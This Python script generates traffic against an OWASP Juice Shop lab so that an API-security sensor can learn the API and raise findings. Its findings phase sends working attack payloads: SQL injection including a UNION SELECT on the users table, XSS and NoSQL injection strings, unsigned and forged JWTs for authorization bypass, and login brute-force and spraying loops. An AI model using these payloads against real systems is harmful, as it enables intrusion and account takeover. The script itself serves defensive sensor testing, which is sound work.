#!/usr/bin/env python3
"""
juice_traffic.py
================
Traffic generator for an OWASP Juice Shop lab instance monitored by an
API-security sensor.

All options live in a YAML config file (default: juice_config.yaml).
Run with:
    python3 juice_traffic.py                       # uses juice_config.yaml
    python3 juice_traffic.py --config other.yaml   # custom path

Phases (toggled in the config):
  warmup    - realistic, high-variety multi-consumer traffic (register ->
              login -> browse) to advance the API through the learning period
              (build distinct-consumer count).
  findings  - detection patterns, split into three populations:
                authenticated    valid sessions (the known lab users)
                unauthenticated  no Authorization header at all / pre-auth
                bad-token        unsigned / expired / long-life JWTs

Targets a deliberately vulnerable Juice Shop training instance. Point base_url
at your own lab only — never at systems you don't own.

Dependencies:  pip install requests pyyaml
"""

import argparse
import os
import random
import sys
import time
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

import juice_common as jc


def build_session():
    s = requests.Session()
    retry = Retry(total=1, backoff_factor=0.1,
                  status_forcelist=[502, 503, 504], allowed_methods=None)
    s.mount("http://", HTTPAdapter(max_retries=retry, pool_maxsize=32))
    s.mount("https://", HTTPAdapter(max_retries=retry, pool_maxsize=32))
    return s


# ── Core requesters ───────────────────────────────────────────────────────────
def register(base, email, password, hdrs, tout):
    """POST /api/Users — register a fresh consumer account."""
    url = f"{base}/api/Users"
    payload = {
        "email": email,
        "password": password,
        "passwordRepeat": password,
        "securityQuestion": {"id": 1},
        "securityAnswer": "lab-answer",
    }
    h = dict(hdrs or {})
    h["Content-Type"] = "application/json"
    try:
        r = requests.post(url, json=payload, headers=h, timeout=tout)
        return r.status_code
    except requests.RequestException:
        return "err"


def auth_get(base, path, token, hdrs, tout):
    h = dict(hdrs)
    if token:
        h["Authorization"] = f"Bearer {token}"
    return requests.get(f"{base}{path}", headers=h, timeout=tout)


# ── WARMUP: realistic multi-consumer traffic for the learning period ─────────
def one_consumer_journey(idx, base, tout):
    email = jc.rand_email("warm")
    pw = jc.rand_password()
    hdrs = jc.consumer_headers(idx)
    code = register(base, email, pw, hdrs, tout)
    jc.bump("warmup.register", code)
    tok = jc.login(base, email, pw, hdrs, tout)
    jc.bump("warmup.login", "ok" if tok else "fail")
    bid = jc.get_user_id(base, tok, tout) if tok else None
    try:
        r = auth_get(base, "/api/Products", tok, hdrs, tout); jc.bump("warmup.products", r.status_code)
        r = requests.get(f"{base}/rest/products/search", params={"q": "juice"}, headers=hdrs, timeout=tout)
        jc.bump("warmup.search", r.status_code)
        if bid:
            r = auth_get(base, f"/rest/basket/{bid}", tok, hdrs, tout); jc.bump("warmup.basket", r.status_code)
        r = auth_get(base, "/rest/user/whoami", tok, hdrs, tout); jc.bump("warmup.whoami", r.status_code)
        r = auth_get(base, "/api/Challenges", tok, hdrs, tout); jc.bump("warmup.challenges", r.status_code)
        if idx % 7 == 0:
            r = requests.post(f"{base}/api/Feedbacks",
                              json={"comment": "Great shop today.", "rating": random.randint(1, 5)},
                              headers=hdrs, timeout=tout)
            jc.bump("warmup.feedback", r.status_code)
    except requests.RequestException as e:
        jc.bump("warmup.error", str(type(e).__name__))


def run_warmup(count, threads, base, tout):
    print(f"[warmup] generating {count} distinct-consumer journeys ...")
    with ThreadPoolExecutor(max_workers=threads) as ex:
        futs = [ex.submit(one_consumer_journey, i, base, tout) for i in range(count)]
        done = 0
        for _ in as_completed(futs):
            done += 1
            if done % 250 == 0:
                print(f"  ... {done}/{count} consumers")
    print("[warmup] complete")


# ── AUTHENTICATED population ──────────────────────────────────────────────────
def run_authenticated(tokens, rounds, base, tout):
    print(f"[authenticated] {len(tokens)} users x {rounds} round(s) ...")
    emails = list(tokens.keys())
    for r_ in range(rounds):
        for idx, email in enumerate(emails):
            token = tokens[email]
            if not token:
                continue
            hdrs = jc.consumer_headers(1000 + idx + r_ * len(emails))
            bid = jc.get_user_id(base, token, tout)
            r = auth_get(base, "/rest/user/whoami", token, hdrs, tout); jc.bump("auth.whoami", r.status_code)
            r = auth_get(base, "/rest/user/authentication-details", token, hdrs, tout); jc.bump("auth.details", r.status_code)
            r = auth_get(base, "/api/Products", token, hdrs, tout); jc.bump("auth.products", r.status_code)
            if bid:
                r = auth_get(base, f"/rest/basket/{bid}", token, hdrs, tout); jc.bump("auth.basket", r.status_code)
            r = auth_get(base, "/rest/order-history", token, hdrs, tout); jc.bump("auth.orders", r.status_code)
            r = auth_get(base, "/api/Addresss", token, hdrs, tout); jc.bump("auth.addresses", r.status_code)
            r = auth_get(base, "/api/Cards", token, hdrs, tout); jc.bump("auth.cards", r.status_code)
            r = auth_get(base, "/api/Challenges", token, hdrs, tout); jc.bump("auth.challenges", r.status_code)


# ── UNAUTHENTICATED population ────────────────────────────────────────────────
def f_unauth_sensitive(base, tout):
    """Sensitive endpoints hit with NO Authorization header."""
    for path in ("/rest/user/whoami", "/rest/order-history", "/api/Users",
                 "/api/Users/1", "/rest/basket/1", "/rest/admin/application-configuration"):
        try:
            r = requests.get(f"{base}{path}", headers=jc.consumer_headers(900), timeout=tout)
            jc.bump("unauth_sensitive", r.status_code)
        except requests.RequestException:
            jc.bump("unauth_sensitive", "err")


def f_unauthenticated_apis(base, tout):
    for path in ("/rest/user/whoami", "/api/Users", "/api/Challenges",
                 "/api/Quantitys", "/rest/captcha", "/rest/languages"):
        try:
            r = requests.get(f"{base}{path}", headers=jc.consumer_headers(990), timeout=tout)
            jc.bump("unauth_apis", r.status_code)
        except requests.RequestException:
            jc.bump("unauth_apis", "err")


def f_sensitive_query_params(base, tout):
    """Sensitive values (email/password/token/card) in the query string."""
    qp = {"email": "victim@juice-sh.op", "password": "Secret123!",
          "token": jc.make_jwt("victim@juice-sh.op"), "card": "4111111111111111"}
    r = requests.post(f"{base}/rest/user/login", params=qp,
                      json={"email": qp["email"], "password": qp["password"]},
                      headers=jc.consumer_headers(905), timeout=tout)
    jc.bump("sensitive_query", r.status_code)
    # security-question leaks the question text for a given email
    r = requests.get(f"{base}/rest/user/security-question",
                     params={"email": "victim@juice-sh.op"},
                     headers=jc.consumer_headers(905), timeout=tout)
    jc.bump("sensitive_query", r.status_code)


def f_injection_reflection(base, tout):
    marker = "INJ" + uuid.uuid4().hex[:6]
    payloads = [f"<script>{marker}</script>", f"' OR '1'='{marker}", f"${{{marker}}}"]
    for p in payloads:
        r = requests.post(f"{base}/api/Feedbacks",
                          json={"comment": p, "rating": 5},
                          headers=jc.consumer_headers(906), timeout=tout)
        jc.bump("injection", r.status_code)
        r = requests.put(f"{base}/rest/products/1/reviews",
                         json={"message": p, "author": "attacker"},
                         headers=jc.consumer_headers(906), timeout=tout)
        jc.bump("injection", r.status_code)


def f_weak_password(base, tout):
    for pw in ("123", "password", "abc", "111111", "qwerty"):
        code = register(base, jc.rand_email("weak"), pw, jc.consumer_headers(907), tout)
        jc.bump("weak_password", code)


def f_sqli_search(base, tout):
    """Classic Juice Shop SQLi on product search."""
    for q in ("' OR '1'='1", "' OR '1'='1' --", "1; SELECT * FROM users --",
              "' UNION SELECT id,email,password,2,3,4,5,6 FROM users --"):
        r = requests.get(f"{base}/rest/products/search", params={"q": q},
                         headers=jc.consumer_headers(911), timeout=tout)
        jc.bump("sqli_search", r.status_code)


def f_tech_info_exposure(base, tout):
    r = requests.post(f"{base}/rest/user/login", data="{not:json,,}",
                      headers={**jc.consumer_headers(908), "Content-Type": "application/json"},
                      timeout=tout)
    jc.bump("tech_info", r.status_code)
    r = requests.post(f"{base}/rest/user/login",
                      json={"email": {"$ne": None}, "password": ["array"]},
                      headers=jc.consumer_headers(908), timeout=tout)
    jc.bump("tech_info", r.status_code)
    r = requests.get(f"{base}/api/Quantitys/not-an-int",
                     headers=jc.consumer_headers(908), timeout=tout)
    jc.bump("tech_info", r.status_code)


def f_excessive_single_user(base, intensity, tout, target):
    for i in range(40 * intensity):
        tok = jc.login(base, target, f"wrong{i}", jc.consumer_headers(909), tout)
        jc.bump("excessive_single", "ok" if tok else "fail")


def f_excessive_across_users(base, intensity, tout, pool_emails):
    pool = list(pool_emails) + [f"target{i}@juice-sh.op" for i in range(60)]
    for i in range(40 * intensity):
        email = pool[i % len(pool)]
        tok = jc.login(base, email, "Password123!", jc.consumer_headers(910 + i), tout)
        jc.bump("excessive_across", "ok" if tok else "fail")


def run_unauthenticated(base, tout, intensity, pool_emails, brute_target):
    print("[unauthenticated] generating no-token + pre-auth patterns ...")
    f_unauthenticated_apis(base, tout)
    f_unauth_sensitive(base, tout)
    f_sensitive_query_params(base, tout)
    f_injection_reflection(base, tout)
    f_weak_password(base, tout)
    f_sqli_search(base, tout)
    f_tech_info_exposure(base, tout)
    f_excessive_single_user(base, intensity, tout, brute_target)
    f_excessive_across_users(base, intensity, tout, pool_emails)
    print("[unauthenticated] complete")


# ── BAD-TOKEN population ──────────────────────────────────────────────────────
def run_bad_tokens(base, tout, first_user):
    print("[bad-token] generating unsigned / expired / long-life JWTs ...")
    # unsigned (alg=none)
    r = auth_get(base, "/rest/user/whoami", jc.make_jwt("attacker@juice-sh.op", alg="none"),
                 jc.consumer_headers(901), tout)
    jc.bump("unsigned_jwt", r.status_code)
    r = auth_get(base, "/rest/basket/1", jc.make_jwt("attacker@juice-sh.op", alg="none"),
                 jc.consumer_headers(901), tout)
    jc.bump("unsigned_jwt_bola", r.status_code)
    # expired
    r = auth_get(base, "/rest/user/whoami",
                 jc.make_jwt(first_user, alg="HS256", exp_delta=-86400),
                 jc.consumer_headers(902), tout)
    jc.bump("expired_jwt", r.status_code)
    # long-life
    r = auth_get(base, "/rest/user/whoami",
                 jc.make_jwt(first_user, alg="HS256", exp_delta=10 * 365 * 86400),
                 jc.consumer_headers(903), tout)
    jc.bump("longlife_jwt", r.status_code)
    # BOLA + bad token: read another user's record with a forged token
    r = auth_get(base, "/api/Users/1", jc.make_jwt(first_user, alg="none"),
                 jc.consumer_headers(904), tout)
    jc.bump("badauth_bola", r.status_code)


# ── Main ───────────────────────────────────────────────────────────────────────
def main():
    ap = argparse.ArgumentParser(description="Juice Shop lab traffic generator (config-driven)")
    ap.add_argument("--config", default="juice_config.yaml",
                    help="path to the YAML config file (default: juice_config.yaml)")
    args = ap.parse_args()

    # Allow running from the repo root or any CWD that contains the config.
    if not os.path.exists(args.config) and os.path.exists(os.path.join(os.path.dirname(__file__), args.config)):
        args.config = os.path.join(os.path.dirname(__file__), args.config)

    cfg = jc.load_config(args.config)
    base = jc.base_url(cfg)
    tout = jc.timeout(cfg)

    runc = cfg.get("run", {}) or {}
    do_warmup = bool(runc.get("warmup", False))
    do_findings = bool(runc.get("findings", False))

    wc = cfg.get("warmup", {}) or {}
    consumers = int(wc.get("consumers", 2500))
    threads = int(wc.get("threads", 16))

    fc = cfg.get("findings", {}) or {}
    auth_rounds = int(fc.get("auth_rounds", 3))
    intensity = int(fc.get("intensity", 1))
    brute_target = jc.brute_target(cfg)

    if not (do_warmup or do_findings):
        sys.exit("Nothing to do: set run.warmup and/or run.findings to true in the config.")

    print(f"config: {args.config}")
    print(f"target: {base}")
    start = time.time()
    timings = {}

    if do_warmup:
        t0 = time.time()
        run_warmup(consumers, threads, base, tout)
        timings["warmup"] = time.time() - t0

    if do_findings:
        t0 = time.time()
        tokens = jc.get_tokens(cfg)
        pool_emails = jc.known_emails(cfg)
        first_user = pool_emails[0] if pool_emails else "admin@juice-sh.op"
        run_authenticated(tokens, auth_rounds, base, tout)
        run_unauthenticated(base, tout, intensity, pool_emails, brute_target)
        run_bad_tokens(base, tout, first_user)
        timings["findings"] = time.time() - t0

    jc.print_summary(timings, time.time() - start)


if __name__ == "__main__":
    main()
